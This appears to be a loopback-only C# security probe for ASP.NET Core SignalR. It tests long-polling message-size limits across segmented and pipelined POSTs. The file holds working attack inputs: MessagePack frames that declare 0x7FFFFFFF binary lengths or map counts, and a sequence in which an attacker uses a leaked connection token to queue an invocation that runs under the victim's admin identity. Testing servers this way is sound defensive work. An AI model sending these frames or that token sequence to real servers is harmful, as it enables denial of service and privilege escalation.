// H30 G-FRESH — inert, sanitized canary probe.
// Question: does the shipped .NET SignalR SERVER bound attacker-declared MessagePack lengths/counts
// before allocation, and enforce MaximumReceiveMessageSize on the LONG-POLLING transport across
// segmented POSTs / a pipelined handshake? Plus a measured dedupe control for the first-bind family.
// No external network, no secrets, no customer data, no destructive payload. Loopback only.

using System.Net;
using System.Net.Http.Headers;
using System.Reflection;
using System.Security.Claims;
using System.Text;
using System.Text.Encodings.Web;
using System.Text.Json;
using Microsoft.AspNetCore.Authentication;
using Microsoft.AspNetCore.Authorization;
using Microsoft.AspNetCore.Builder;
using Microsoft.AspNetCore.Hosting;
using Microsoft.AspNetCore.Hosting.Server;
using Microsoft.AspNetCore.Hosting.Server.Features;
using Microsoft.AspNetCore.Http;
using Microsoft.AspNetCore.SignalR;
using Microsoft.Extensions.DependencyInjection;
using Microsoft.Extensions.Logging;
using Microsoft.Extensions.Options;

internal static class Program
{
    private static HttpClient _http = null!;
    private static string _base = "";
    private const int Limit = 1024;

    private static async Task<int> Main()
    {
        var infoVersion = typeof(Hub).Assembly.GetCustomAttribute<AssemblyInformationalVersionAttribute>()?.InformationalVersion ?? "?";
        var runtime = System.Runtime.InteropServices.RuntimeInformation.FrameworkDescription;
        Console.WriteLine($"TRAIN aspnetcore={infoVersion} runtime={runtime} os={Environment.OSVersion.VersionString} limit={Limit}");

        var builder = WebApplication.CreateBuilder();
        builder.Logging.SetMinimumLevel(LogLevel.Warning);
        builder.WebHost.UseUrls("http://127.0.0.1:0");
        builder.Services.AddAuthentication("Probe").AddScheme<AuthenticationSchemeOptions, ProbeAuthHandler>("Probe", _ => { });
        builder.Services.AddAuthorization();
        builder.Services.AddSignalR(o =>
        {
            o.MaximumReceiveMessageSize = Limit;
            o.EnableDetailedErrors = true;
            o.MaximumParallelInvocationsPerClient = 1;
        }).AddMessagePackProtocol();

        var app = builder.Build();
        app.UseAuthentication();
        app.UseAuthorization();
        app.MapGet("/stats", () =>
        {
            GC.Collect();
            GC.WaitForPendingFinalizers();
            GC.Collect();
            return Results.Text($"{GC.GetTotalMemory(false)}|{Environment.WorkingSet}");
        });
        app.MapHub<ProbeHub>("/hub").RequireAuthorization();

        await app.StartAsync();
        _base = app.Services.GetRequiredService<IServer>().Features.Get<IServerAddressesFeature>()!.Addresses.First();
        Console.WriteLine($"SERVER {_base}");
        _http = new HttpClient { BaseAddress = new Uri(_base), Timeout = TimeSpan.FromSeconds(20) };

        try
        {
            await ArmControlAsync();
            await ArmLimitBoundaryAsync();
            await ArmTwoMessagesAsync();
            await ArmOversizeSingleAsync();
            await ArmOversizeSplitAsync();
            await ArmHandshakePipelinedAsync();
            await ArmMsgPackBinaryLengthAsync();
            await ArmMsgPackMapCountAsync();
            await ArmPreTransportSendAsync();
            Console.WriteLine("SERVER_ALIVE=yes");
        }
        catch (Exception ex)
        {
            Console.WriteLine($"HARNESS_ERROR {ex.GetType().Name}: {ex.Message}");
        }
        finally
        {
            await app.StopAsync();
        }
        return 0;
    }

    // ---------- arms ----------

    // A0 control: negotiate -> handshake -> poll -> Ping -> poll result.
    private static async Task ArmControlAsync()
    {
        var (token, _) = await NegotiateAsync("victim");
        await SendAsync(token, "victim", HandshakeFrame("json"));
        var hs = await PollAsync(token, "victim");
        await SendAsync(token, "victim", JsonInvocation("1", "Ping", "hello"));
        var r = await PollAsync(token, "victim");
        Console.WriteLine($"ARM control handshake={Clean(hs)} result={Clean(r)} ok={Clean(r).Contains("hello")}");
    }

    // A1 boundary: text payload of exactly Limit-1 is accepted; exactly Limit is rejected
    //    (the sliding window includes the record separator, so the effective text payload
    //     bound is Limit-1; a strictness, not a bypass).
    private static async Task ArmLimitBoundaryAsync()
    {
        foreach (var size in new[] { Limit - 1, Limit })
        {
            var (token, _) = await NegotiateAsync("victim");
            await SendAsync(token, "victim", HandshakeFrame("json"));
            await PollAsync(token, "victim");
            var frame = JsonInvocationPadded("1", "Ping", size);
            var status = await SendAsync(token, "victim", frame);
            var r = Clean(await PollAsync(token, "victim"));
            Console.WriteLine($"ARM boundary payload={size} post={status} poll={r}");
        }
    }

    // A2 two complete messages whose aggregate exceeds Limit are per-message bounded:
    //    both must dispatch (the limit is per message, not per buffer).
    private static async Task ArmTwoMessagesAsync()
    {
        var (token, _) = await NegotiateAsync("victim");
        await SendAsync(token, "victim", HandshakeFrame("json"));
        await PollAsync(token, "victim");
        var two = Concat(TextPaddedInvocation("1", "Ping", 600), TextPaddedInvocation("2", "Ping", 600));
        var status = await SendAsync(token, "victim", two);
        var r1 = Clean(await PollAsync(token, "victim"));
        var r2 = Clean(await PollAsync(token, "victim"));
        Console.WriteLine($"ARM twomsgs post={status} poll1={r1} poll2={r2}");
    }

    // A3 one oversized message in a single POST: framework must reject, no dispatch, no big allocation.
    private static async Task ArmOversizeSingleAsync()
    {
        var before = await StatsAsync();
        var (token, _) = await NegotiateAsync("victim");
        await SendAsync(token, "victim", HandshakeFrame("json"));
        await PollAsync(token, "victim");
        var frame = JsonInvocationPadded("1", "Ping", 4096);
        var status = await SendAsync(token, "victim", frame);
        var r = Clean(await PollAsync(token, "victim"));
        var after = await StatsAsync();
        Console.WriteLine($"ARM oversize1 post={status} poll={r} stats={Delta(before, after)}");
    }

    // A4 the same oversized message split across two POSTs (segmentation): the window must reject
    //    on the first partial POST (buffer already exceeds Limit with no terminator).
    private static async Task ArmOversizeSplitAsync()
    {
        var before = await StatsAsync();
        var (token, _) = await NegotiateAsync("victim");
        await SendAsync(token, "victim", HandshakeFrame("json"));
        await PollAsync(token, "victim");
        var frame = JsonInvocationPadded("1", "Ping", 4096);
        var half = frame.Length / 2;
        var st1 = await SendAsync(token, "victim", frame[..half]);
        var r1 = Clean(await PollAsync(token, "victim"));
        var st2 = await SendAsync(token, "victim", frame[half..]);
        var after = await StatsAsync();
        Console.WriteLine($"ARM split part1={st1} poll_after_part1={r1} part2={st2} stats={Delta(before, after)}");
    }

    // A5 handshake and an oversized first message pipelined into one POST: handshake succeeds,
    //    then the dispatch window rejects the remainder.
    private static async Task ArmHandshakePipelinedAsync()
    {
        var before = await StatsAsync();
        var (token, _) = await NegotiateAsync("victim");
        var body = Concat(HandshakeFrame("json"), JsonInvocationPadded("1", "Ping", 4096));
        var status = await SendAsync(token, "victim", body);
        var r = Clean(await PollAsync(token, "victim"));
        var after = await StatsAsync();
        Console.WriteLine($"ARM pipehs post={status} poll={r} stats={Delta(before, after)}");
    }

    // A6 MessagePack: a byte[] argument whose BIN32 header declares 0x7FFFFFFF with no bytes.
    //    Frame is ~30 bytes; a pre-allocation would show in the stats delta.
    private static async Task ArmMsgPackBinaryLengthAsync()
    {
        var before = await StatsAsync();
        var (token, _) = await NegotiateAsync("victim");
        await SendAsync(token, "victim", HandshakeFrame("messagepack"));
        await PollAsync(token, "victim");
        var frame = MsgPackInvocation("1", "ByteLen", bin32DeclaredLength: true);
        var status = await SendAsync(token, "victim", frame);
        var r = Clean(await PollAsync(token, "victim"));
        // connection must survive: a benign invocation follows
        var status2 = await SendAsync(token, "victim", MsgPackInvocation("2", "Ping", pad: 4));
        var r2 = Clean(await PollAsync(token, "victim"));
        var after = await StatsAsync();
        Console.WriteLine($"ARM msgpack_bin post={status} poll={r} follow={status2}/{r2} stats={Delta(before, after)}");
    }

    // A7 MessagePack: headers map32 declaring int.MaxValue entries in a ~15-byte frame.
    private static async Task ArmMsgPackMapCountAsync()
    {
        var before = await StatsAsync();
        var (token, _) = await NegotiateAsync("victim");
        await SendAsync(token, "victim", HandshakeFrame("messagepack"));
        await PollAsync(token, "victim");
        var frame = MsgPackInvocation("1", "Ping", mapCountDeclaredHuge: true);
        var status = await SendAsync(token, "victim", frame);
        var r = Clean(await PollAsync(token, "victim"));
        var after = await StatsAsync();
        Console.WriteLine($"ARM msgpack_map post={status} poll={r} stats={Delta(before, after)}");
    }

    // A8 dedupe control (VULN-245161 first-bind family): the victim negotiates (token leaked to the
    //    attacker); the attacker queues a handshake + invocation with NO transport attached; the
    //    victim's first poll binds the principal. Readback = the queued invocation's identity.
    private static async Task ArmPreTransportSendAsync()
    {
        var (token, _) = await NegotiateAsync("victim");
        var hs = await SendAsync(token, "attacker", HandshakeFrame("json"));
        var inv = await SendAsync(token, "attacker", JsonInvocation("1", "WhoAmI", null));
        var r1 = Clean(await PollAsync(token, "victim"));
        var r2 = Clean(await PollAsync(token, "victim"));
        Console.WriteLine($"ARM pretransport post_handshake={hs} post_invoke={inv} poll1={r1} poll2={r2}");
    }

    // ---------- long-polling client ----------

    private static async Task<(string Token, string Id)> NegotiateAsync(string user)
    {
        using var req = new HttpRequestMessage(HttpMethod.Post, "/hub/negotiate?negotiateVersion=1");
        req.Headers.Add("X-Probe-User", user);
        using var res = await _http.SendAsync(req);
        var body = await res.Content.ReadAsStringAsync();
        using var doc = JsonDocument.Parse(body);
        var root = doc.RootElement;
        var token = root.GetProperty("connectionToken").GetString()!;
        var id = root.GetProperty("connectionId").GetString()!;
        return (token, id);
    }

    private static async Task<int> SendAsync(string token, string user, byte[] body)
    {
        using var req = new HttpRequestMessage(HttpMethod.Post, $"/hub?id={Uri.EscapeDataString(token)}");
        req.Headers.Add("X-Probe-User", user);
        req.Content = new ByteArrayContent(body);
        req.Content.Headers.ContentType = new MediaTypeHeaderValue("application/octet-stream");
        using var res = await _http.SendAsync(req);
        return (int)res.StatusCode;
    }

    private static async Task<string> PollAsync(string token, string user)
    {
        using var cts = new CancellationTokenSource(TimeSpan.FromSeconds(6));
        try
        {
            using var req = new HttpRequestMessage(HttpMethod.Get, $"/hub?id={Uri.EscapeDataString(token)}");
            req.Headers.Add("X-Probe-User", user);
            using var res = await _http.SendAsync(req, HttpCompletionOption.ResponseHeadersRead, cts.Token);
            var bytes = await res.Content.ReadAsByteArrayAsync(cts.Token);
            return $"{{{(int)res.StatusCode}}}:{Esc(Encoding.UTF8.GetString(bytes))}";
        }
        catch (OperationCanceledException)
        {
            return "TIMEOUT";
        }
        catch (Exception ex)
        {
            return $"ERR:{ex.GetType().Name}";
        }
    }

    private static async Task<string> StatsAsync()
    {
        using var res = await _http.GetAsync("/stats");
        return (await res.Content.ReadAsStringAsync()).Trim();
    }

    private static string Delta(string before, string after)
    {
        static (long m, long w) Parse(string s)
        {
            var p = s.Split('|');
            return (long.Parse(p[0]), long.Parse(p[1]));
        }
        var (m0, w0) = Parse(before);
        var (m1, w1) = Parse(after);
        return $"managed_kb={(m1 - m0) / 1024} ws_kb={(w1 - w0) / 1024}";
    }

    // ---------- frame builders (bytes only; no crypto, no files) ----------

    private static byte[] HandshakeFrame(string protocol) =>
        Encoding.UTF8.GetBytes($"{{\"protocol\":\"{protocol}\",\"version\":1}}\u001e");

    private static byte[] JsonInvocation(string id, string target, string? arg)
    {
        var args = arg is null ? "[]" : $"[\"{arg}\"]";
        var s = $"{{\"type\":1,\"invocationId\":\"{id}\",\"target\":\"{target}\",\"arguments\":{args}}}";
        return Encoding.UTF8.GetBytes(s + "\u001e");
    }

    // Builds an invocation whose JSON payload (excluding the 0x1e record separator) is exactly size bytes.
    private static byte[] JsonInvocationPadded(string id, string target, int size)
    {
        const string head = "{\"type\":1,\"invocationId\":\"1\",\"target\":\"";
        var mid = $"\",\"arguments\":[\"";
        var tail = "\"]}";
        var padLen = size - head.Length - mid.Length - tail.Length;
        if (padLen < 0) throw new ArgumentOutOfRangeException(nameof(size));
        var s = head + target + mid + new string('A', padLen) + tail;
        if (s.Length != size) throw new InvalidOperationException($"{s.Length}!={size}");
        return Encoding.UTF8.GetBytes(s + "\u001e");
    }

    private static byte[] TextPaddedInvocation(string id, string target, int size)
    {
        const string head = "{\"type\":1,\"invocationId\":\"";
        var mid = "\",\"target\":\"";
        var mid2 = "\",\"arguments\":[\"";
        var tail = "\"]}";
        var pad = size - head.Length - id.Length - mid.Length - target.Length - mid2.Length - tail.Length;
        var s = head + id + mid + target + mid2 + new string('A', pad) + tail;
        return Encoding.UTF8.GetBytes(s + "\u001e");
    }

    private static byte[] MsgPackInvocation(string id, string target, bool bin32DeclaredLength = false, bool mapCountDeclaredHuge = false, int pad = 0)
    {
        var b = new List<byte>();
        b.Add(0x95);                       // array(5)
        b.Add(0x01);                       // messageType = Invocation
        if (mapCountDeclaredHuge)
        {
            b.Add(0xDF);                   // map32
            b.AddRange(new byte[] { 0x7F, 0xFF, 0xFF, 0xFF }); // 0x7FFFFFFF entries (big-endian), no bytes follow
        }
        else
        {
            b.Add(0x80);                   // map(0)
        }
        b.Add((byte)(0xA0 | id.Length));
        b.AddRange(Encoding.ASCII.GetBytes(id));
        b.Add((byte)(0xA0 | target.Length));
        b.AddRange(Encoding.ASCII.GetBytes(target));
        b.Add(0x91);                       // arguments array(1)
        if (bin32DeclaredLength)
        {
            b.Add(0xC6);                   // bin32
            b.AddRange(new byte[] { 0x7F, 0xFF, 0xFF, 0xFF }); // declared 0x7FFFFFFF (big-endian), zero payload bytes
        }
        else if (target == "Ping")
        {
            b.Add((byte)(0xA0 | pad));
            b.AddRange(Encoding.ASCII.GetBytes(new string('B', pad)));
        }
        else
        {
            b.Add(0xC4); b.Add(0x00);      // bin8, length 0
        }
        // length prefix (VarInt) for the SignalR binary framing
        var payload = b.ToArray();
        var prefix = new List<byte>();
        var len = (uint)payload.Length;
        while (len >= 0x80) { prefix.Add((byte)(len | 0x80)); len >>= 7; }
        prefix.Add((byte)len);
        return prefix.Concat(payload).ToArray();
    }

    private static byte[] Concat(params byte[][] parts) => parts.SelectMany(p => p).ToArray();

    private static string Esc(string s) => s.Replace("\u001e", "\\RS").Replace("\n", " ");

    private static string Clean(string s) => s.Length > 320 ? s[..320] + "..." : s;
}

[Authorize]
public sealed class ProbeHub : Hub
{
    public string WhoAmI() => $"{Context.User?.Identity?.Name}|admin={Context.User?.IsInRole("Admin")}";
    public string Ping(string s) => s;
    public int ByteLen(byte[] b) => b.Length;
}

public sealed class ProbeAuthHandler : AuthenticationHandler<AuthenticationSchemeOptions>
{
    public ProbeAuthHandler(IOptionsMonitor<AuthenticationSchemeOptions> options, ILoggerFactory logger, UrlEncoder encoder)
        : base(options, logger, encoder) { }

    protected override Task<AuthenticateResult> HandleAuthenticateAsync()
    {
        var name = Request.Headers["X-Probe-User"].ToString();
        if (string.IsNullOrEmpty(name))
        {
            return Task.FromResult(AuthenticateResult.NoResult());
        }
        var role = name == "victim" ? "Admin" : "Member";
        var identity = new ClaimsIdentity(new[]
        {
            new Claim(ClaimTypes.NameIdentifier, name),
            new Claim(ClaimTypes.Name, name),
            new Claim(ClaimTypes.Role, role),
        }, "Probe");
        return Task.FromResult(AuthenticateResult.Success(new AuthenticationTicket(new ClaimsPrincipal(identity), "Probe")));
    }
}
